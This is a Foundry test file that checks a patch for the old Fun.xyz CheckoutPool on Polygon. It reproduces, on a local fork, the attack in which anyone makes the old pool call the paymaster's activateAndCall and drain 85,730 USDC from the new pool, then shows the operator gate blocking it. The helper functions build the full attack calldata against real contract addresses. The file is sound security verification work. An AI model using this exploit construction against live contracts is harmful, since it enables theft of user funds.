// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the old Fun.xyz CheckoutPool ("old BOC", Polygon, March 2026).
//
// The fix (patch/fix.diff): the old CheckoutPool at 0x1304...c01A gets the operator gate
// the protocol shipped in its later CheckoutPool (0x1929...d215): an `operator` address
// (appended after the existing state), `setOperator()` (onlyOwner) and an `onlyOperator`
// modifier on swap() and bridge(), the two functions that make the pool issue a call to a
// caller-chosen target with caller-chosen calldata. The old pool is still an operator of
// CheckoutPaymaster, so before the fix anyone could make it call
// CheckoutPaymaster.activateAndCall(CheckoutPool, execute(...)) and drain the new pool.
//
// patch/runtime/<address>.hex is patch/src/src/CheckoutPool.sol compiled with the
// on-chain contract's exact settings (solc 0.8.20, optimizer 200, paris; the verified
// source reproduces the on-chain runtime byte for byte), the ENTRY_POINT immutable
// carried over from the deployed code.
//
// Run offline: _shared/run_poc.sh 2026-03-unverified_1304_exp -vv

address constant TX_SENDER = 0x6fF2bE5D0E5B3974a818731E3FF6EEEc8cd9D970;
address constant ATTACK_CONTRACT = 0x9A5fe6e6A27f7eacE0782b89e6b216849d871E4f;
address constant ATTACK_ACCOUNT = 0xB648db3bD2f7646D648570CF5765495D46011Ae1;
address constant OLD_BOC = 0x13046f513802De93f3fC48f0cDb2Cb7df22Ec01A;
address constant CHECKOUT_POOL = 0x1929347E025D4F5F8D6B2Bd2261e2f4EfcAcd215;
address constant CHECKOUT_PAYMASTER = 0xD649aC385EfE8CE69EcE9D2E61aE602e2893C586;
address constant USDC_TOKEN = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;

struct PatchUserOperation {
    address sender;
    uint256 nonce;
    bytes initCode;
    bytes callData;
    uint256 callGasLimit;
    uint256 verificationGasLimit;
    uint256 preVerificationGas;
    uint256 maxFeePerGas;
    uint256 maxPriorityFeePerGas;
    bytes paymasterAndData;
    bytes signature;
}

// The old pool's own structs (src/interfaces/CheckoutPoolInterface.sol of 0x1304...c01A).
struct OldCheckoutParams {
    bytes32 userOpHash;
    address targetAsset;
    uint96 targetChainId;
    uint128 targetAmount;
    uint128 expiration;
}

struct OldCheckoutState {
    OldCheckoutParams params;
    address heldAsset;
    uint256 heldAmount;
}

struct OldSwapParams {
    address target;
    address spender;
    bytes callData;
    address receivedAsset;
}

struct OldBridgeParams {
    address target;
    address spender;
    bytes callData;
    address bridgeReceivedAsset;
    uint256 minBridgeReceivedAmount;
}

interface IOldCheckoutPool {
    function deposit(OldCheckoutState calldata checkout) external;
    function swap(address depositAddress, OldSwapParams calldata swapParams) external;
    function bridge(address depositAddress, OldBridgeParams calldata bridgeParams) external;
    function checkoutExists(address depositAddress) external view returns (bool);
    function _ALLOW_ALL_() external view returns (bool);
    function owner() external view returns (address);
    // added by the patch
    function operator() external view returns (address);
    function setOperator(address newOperator) external;
}

interface INewCheckoutPool {
    function execute(address depositAddress, PatchUserOperation[] calldata ops) external;
    function checkoutExists(address depositAddress) external view returns (bool);
    function _POOL_EXCESS_(address asset) external view returns (uint256);
}

interface IPaymasterLike {
    function activateAndCall(address target, bytes calldata callData) external payable returns (bytes memory);
    function isOperatorAllowed(address operator) external view returns (bool);
}

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

/// A bridge adapter as an honest operator would use it: it pulls exactly the allowance the
/// pool set for it.
contract MockBridge {
    function pull(address token, address from, uint256 amount) external {
        require(IERC20Like(token).transferFrom(from, address(this), amount), "pull failed");
    }
}

contract UnverifiedCheckoutPoolPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x13046f513802de93f3fc48f0cdb2cb7df22ec01a.hex";
    bytes4 constant ONLY_OPERATOR_ALLOWED = bytes4(keccak256("OnlyOperatorAllowed(address,address)"));

    IOldCheckoutPool constant oldPool = IOldCheckoutPool(OLD_BOC);
    INewCheckoutPool constant pool = INewCheckoutPool(CHECKOUT_POOL);
    IERC20Like constant usdc = IERC20Like(USDC_TOKEN);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", 84_291_586);
        vm.label(OLD_BOC, "Old CheckoutPool (BOC)");
        vm.label(CHECKOUT_POOL, "CheckoutPool");
        vm.label(CHECKOUT_PAYMASTER, "CheckoutPaymaster");
        vm.label(USDC_TOKEN, "USDC");
    }

    function _applyPatch() internal {
        vm.etch(OLD_BOC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // ---- the attack, as in test/unverified_1304_exp.sol --------------------------------

    function _observedOps() internal pure returns (PatchUserOperation[] memory ops) {
        ops = new PatchUserOperation[](1);
        ops[0] = PatchUserOperation({
            sender: ATTACK_ACCOUNT,
            nonce: 1,
            initCode: "",
            callData: "",
            callGasLimit: 62_646,
            verificationGasLimit: 75_826,
            preVerificationGas: 51_638,
            maxFeePerGas: 189_054_399_157,
            maxPriorityFeePerGas: 49_500_000_000,
            paymasterAndData: abi.encodePacked(ATTACK_ACCOUNT, bytes7(0)),
            signature: new bytes(32)
        });
    }

    function _activateAndCallExecute() internal pure returns (bytes memory) {
        bytes memory executeCall = abi.encodeWithSelector(INewCheckoutPool.execute.selector, ATTACK_CONTRACT, _observedOps());
        return abi.encodeWithSelector(IPaymasterLike.activateAndCall.selector, CHECKOUT_POOL, executeCall);
    }

    function _attackBridgeParams() internal pure returns (OldBridgeParams memory) {
        return OldBridgeParams({
            target: CHECKOUT_PAYMASTER,
            spender: ATTACK_CONTRACT,
            callData: _activateAndCallExecute(),
            bridgeReceivedAsset: USDC_TOKEN,
            minBridgeReceivedAmount: 0
        });
    }

    function _attackSwapParams() internal pure returns (OldSwapParams memory) {
        return OldSwapParams({
            target: CHECKOUT_PAYMASTER,
            spender: ATTACK_CONTRACT,
            callData: _activateAndCallExecute(),
            receivedAsset: USDC_TOKEN
        });
    }

    function _attackViaBridge() internal {
        vm.startPrank(TX_SENDER, TX_SENDER);
        oldPool.bridge(ATTACK_CONTRACT, _attackBridgeParams());
        vm.stopPrank();
    }

    // ---- control: original code ---------------------------------------------------------

    function test_vulnerable_bridgeDrainsCheckoutPool() public {
        uint256 poolUsdcBefore = usdc.balanceOf(CHECKOUT_POOL);
        uint256 excessBefore = pool._POOL_EXCESS_(USDC_TOKEN);
        assertTrue(oldPool._ALLOW_ALL_(), "old pool allow-all");
        assertTrue(IPaymasterLike(CHECKOUT_PAYMASTER).isOperatorAllowed(OLD_BOC), "old pool is a paymaster operator");
        assertEq(usdc.balanceOf(ATTACK_ACCOUNT), 0);

        _attackViaBridge();

        assertEq(usdc.balanceOf(ATTACK_ACCOUNT), 85_730e6, "attacker smart account received the checkout payout");
        assertEq(poolUsdcBefore - usdc.balanceOf(CHECKOUT_POOL), 85_730e6, "CheckoutPool lost 85,730 USDC");
        assertEq(excessBefore - pool._POOL_EXCESS_(USDC_TOKEN), 85_729e6, "pool excess spent");
        emit log_named_decimal_uint("attacker smart account USDC (original code)", usdc.balanceOf(ATTACK_ACCOUNT), 6);
    }

    /// swap() is the same door: on the original code it also lets anyone make the old pool
    /// call activateAndCall(), which is why the patch gates it too.
    function test_vulnerable_swapAlsoDrainsCheckoutPool() public {
        vm.prank(TX_SENDER, TX_SENDER);
        oldPool.swap(ATTACK_CONTRACT, _attackSwapParams());
        assertEq(usdc.balanceOf(ATTACK_ACCOUNT), 85_730e6, "attacker smart account received the checkout payout via swap()");
        emit log_named_decimal_uint("attacker smart account USDC via swap() (original code)", usdc.balanceOf(ATTACK_ACCOUNT), 6);
    }

    // ---- patched code -------------------------------------------------------------------

    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolUsdcBefore = usdc.balanceOf(CHECKOUT_POOL);
        uint256 excessBefore = pool._POOL_EXCESS_(USDC_TOKEN);
        assertEq(oldPool.operator(), address(0), "no operator set yet");

        vm.expectRevert(abi.encodeWithSelector(ONLY_OPERATOR_ALLOWED, TX_SENDER, address(0)));
        _attackViaBridge();

        assertEq(usdc.balanceOf(ATTACK_ACCOUNT), 0, "attacker smart account got nothing");
        assertEq(usdc.balanceOf(CHECKOUT_POOL), poolUsdcBefore, "CheckoutPool USDC unchanged");
        assertEq(pool._POOL_EXCESS_(USDC_TOKEN), excessBefore, "pool excess unchanged");
        assertTrue(pool.checkoutExists(ATTACK_CONTRACT), "the new pool's checkout was not executed");
        emit log_named_decimal_uint("CheckoutPool USDC after the blocked attack", usdc.balanceOf(CHECKOUT_POOL), 6);
    }

    function test_patched_swapIsOperatorOnly() public {
        _applyPatch();
        uint256 poolUsdcBefore = usdc.balanceOf(CHECKOUT_POOL);

        vm.expectRevert(abi.encodeWithSelector(ONLY_OPERATOR_ALLOWED, TX_SENDER, address(0)));
        vm.prank(TX_SENDER, TX_SENDER);
        oldPool.swap(ATTACK_CONTRACT, _attackSwapParams());

        assertEq(usdc.balanceOf(ATTACK_ACCOUNT), 0);
        assertEq(usdc.balanceOf(CHECKOUT_POOL), poolUsdcBefore);
    }

    /// An honest checkout still bridges when the owner-appointed operator drives it.
    function test_patched_operatorCanBridgeHonestCheckout() public {
        _applyPatch();
        address operator = makeAddr("operator");
        address user = makeAddr("user");
        MockBridge bridgeAdapter = new MockBridge();

        // owner() is whatever the fork state holds for the owner slot (the dump is sparse).
        vm.prank(oldPool.owner());
        oldPool.setOperator(operator);
        assertEq(oldPool.operator(), operator);

        // A user locks 100 USDC for a checkout to be paid on Ethereum (chain 1).
        uint256 amount = 100e6;
        deal(USDC_TOKEN, user, amount);
        OldCheckoutState memory checkout = OldCheckoutState({
            params: OldCheckoutParams({
                userOpHash: keccak256("honest userOp"),
                targetAsset: USDC_TOKEN,
                targetChainId: 1,
                targetAmount: uint128(amount),
                expiration: uint128(block.timestamp + 1 hours)
            }),
            heldAsset: USDC_TOKEN,
            heldAmount: amount
        });
        vm.startPrank(user);
        usdc.approve(OLD_BOC, amount);
        oldPool.deposit(checkout);
        vm.stopPrank();
        assertTrue(oldPool.checkoutExists(user));

        OldBridgeParams memory params = OldBridgeParams({
            target: address(bridgeAdapter),
            spender: address(bridgeAdapter),
            callData: abi.encodeCall(MockBridge.pull, (USDC_TOKEN, OLD_BOC, amount)),
            bridgeReceivedAsset: USDC_TOKEN,
            minBridgeReceivedAmount: amount
        });

        // A stranger still cannot drive it ...
        vm.expectRevert(abi.encodeWithSelector(ONLY_OPERATOR_ALLOWED, TX_SENDER, operator));
        vm.prank(TX_SENDER);
        oldPool.bridge(user, params);

        // ... the operator can.
        vm.prank(operator);
        oldPool.bridge(user, params);

        assertEq(usdc.balanceOf(address(bridgeAdapter)), amount, "bridge adapter received the held USDC");
        assertFalse(oldPool.checkoutExists(user), "checkout closed after bridging");
    }
}
